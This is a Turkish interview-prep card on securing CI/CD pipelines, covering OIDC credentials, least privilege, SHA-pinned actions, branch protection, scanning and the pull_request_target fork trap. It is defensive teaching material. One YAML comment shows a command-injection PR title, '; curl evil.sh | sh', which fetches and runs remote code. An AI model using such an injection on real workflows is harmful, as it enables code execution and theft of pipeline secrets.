---
id: be-ops-cicd-security
baslik: CI/CD hattını saldırgana karşı nasıl korursun? En önemli beş önlem
soru_en: How do you secure a CI/CD pipeline? Which measures come first, and why?
konu: devops
zorluk: orta
onem: iyi
tur: kavram
dakika: 7
etiketler: ["ci-cd","security","github-actions","supply-chain","oidc"]
kaynaklar: ["sbe:be-ops-cicd-security"]
ilgili: ["sec-secrets-supply-chain","ops-gha-debugging","ops-config-secrets"]
sahip: w6
---
## Soru

CI/CD hattın üretime yazma yetkisine sahip. Saldırgan gözüyle bak: nereden girer? En önemli beş önlemi sırala ve her birinin hangi saldırıyı kestiğini söyle.

## İpuçları

1. Hat hangi secret’lara erişiyor? Biri sızarsa ne yapılabilir?
2. `uses: birisi/action@v3` yazdığında hangi kodu çalıştırdığını kim belirler?
3. Fork’tan gelen PR’ın kodu senin runner’ında çalışıyor. Yanında ne var?
4. Tek kişi, review olmadan üretime kod çıkarabilir mi?

## Kısa cevap

Önce secret’ları kısa ömürlü ve dar kapsamlı yaparım, üçüncü parti kodu sabitler ve tararım, `main` dalını ve üretim ortamını onayla korurum. ==CI’a yazabilen kişi üretime de yazabilir; hattı üretim sistemi gibi koru.==

## Cevap

### Saldırı yüzeyi

```text
kod/PR  ->  workflow  ->  bağımlılık + action  ->  paket  ->  deploy kimliği  ->  üretim
 kötü PR    ayar değişikliği   ele geçmiş paket     değiştirilmiş   çalınan anahtar
```

### Öncelikli beş

**1. Secret yönetimi.** Secret repoda değil, CI kasasında ve ortam bazında durur. Uzun ömürlü bulut anahtarı yerine OIDC kullan: workflow her koşuda birkaç dakikalık kimlik alır, çalınacak kalıcı anahtar kalmaz.

```yaml
permissions:
  contents: read
  id-token: write            # OIDC token'ı için
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    steps:
      - uses: aws-actions/configure-aws-credentials@<commit-sha>
        with:
          role-to-assume: arn:aws:iam::123456789012:role/deploy-api
          aws-region: eu-central-1
```

Bulut tarafındaki güven kuralını repo ve ortam adına daralt. Yoksa başka bir repo da aynı rolü alabilir.

**2. En az yetki.** `permissions` varsayılanını salt okunur yap. Deploy kullanıcısı yalnız dağıtım yapabilsin, veritabanını silemesin.

**3. Üçüncü parti kodu sabitle.** Git etiketi taşınabilir. Mart 2025’te `tj-actions/changed-files` ele geçirildi, etiketleri kötü bir commit’e çevrildi ve secret’lar log’lara döküldü. ==Action’ı etikete değil tam commit SHA’sına sabitle==, güncellemeyi Dependabot ya da Renovate PR olarak açsın. Paketlerde lockfile ve `npm ci` kullan.

**4. Dal ve ortam koruması.** `main`’e doğrudan push yok, zorunlu review ve kontroller var. `environment: production` onay ister. `.github/workflows` değişikliği için CODEOWNERS ile ayrıca onay iste.

**5. Tarama.** Bağımlılık (Dependabot, OWASP Dependency-Check), image (Trivy), secret (push protection, gitleaks) ve statik analiz (CodeQL, SonarQube). Yeni kritik bulguda merge’i durdur, eski bulguları ayrı bir listede erit.

### Fork tuzağı

`pull_request` ile çalışan fork PR’ı secret alamaz. `pull_request_target` ise hedef reponun yetkisiyle çalışır. Bu olayda PR’ın kodunu checkout edip çalıştırırsan yabancı kod secret’larınla koşar. `actions/checkout` v7 bu olayda fork PR’ının kodunu çekmeyi varsayılan olarak engeller, eski sürümler engellemez.

Benzer bir açık: PR başlığını doğrudan shell’e koymak.

```yaml
# açık: başlık "; curl evil.sh | sh" olabilir
- run: echo "${{ github.event.pull_request.title }}"
# güvenli: değer ortam değişkeni olarak gelir
- run: echo "$TITLE"
  env: { TITLE: "${{ github.event.pull_request.title }}" }
```

### Sonra gelenler

- Paketi imzala ve kaynağını kanıtla (artifact attestation, Sigstore). Dağıtırken doğrula.
- dev, staging ve prod için ayrı hesap ve ayrı secret.
- Self-hosted runner’ı herkese açık repoda kullanma, her iş sonunda sıfırla.
- Kim, ne zaman, hangi SHA’yı dağıttı: audit log.

## Aklında kalsın

- OIDC ile kalıcı anahtarı kaldır.
- `permissions` salt okunur başlasın.
- Action’lar SHA’ya sabit.
- Dal koruması ve üretim onayı.
- Fork kodunu secret ile çalıştırma.

## Tuzaklar

- On üç maddelik liste sayıp hiçbirinin nedenini söylememek.
- GitHub’ın log maskesine güvenmek. Base64’e çevrilmiş secret maskelenmez.

## Devamı sorulabilir

- CI secret’larının sızdığını öğrendin. İlk saatte ne yaparsın?
- Bir bağımlılık taraması 200 bulgu döndürürse nasıl önceliklendirirsin?
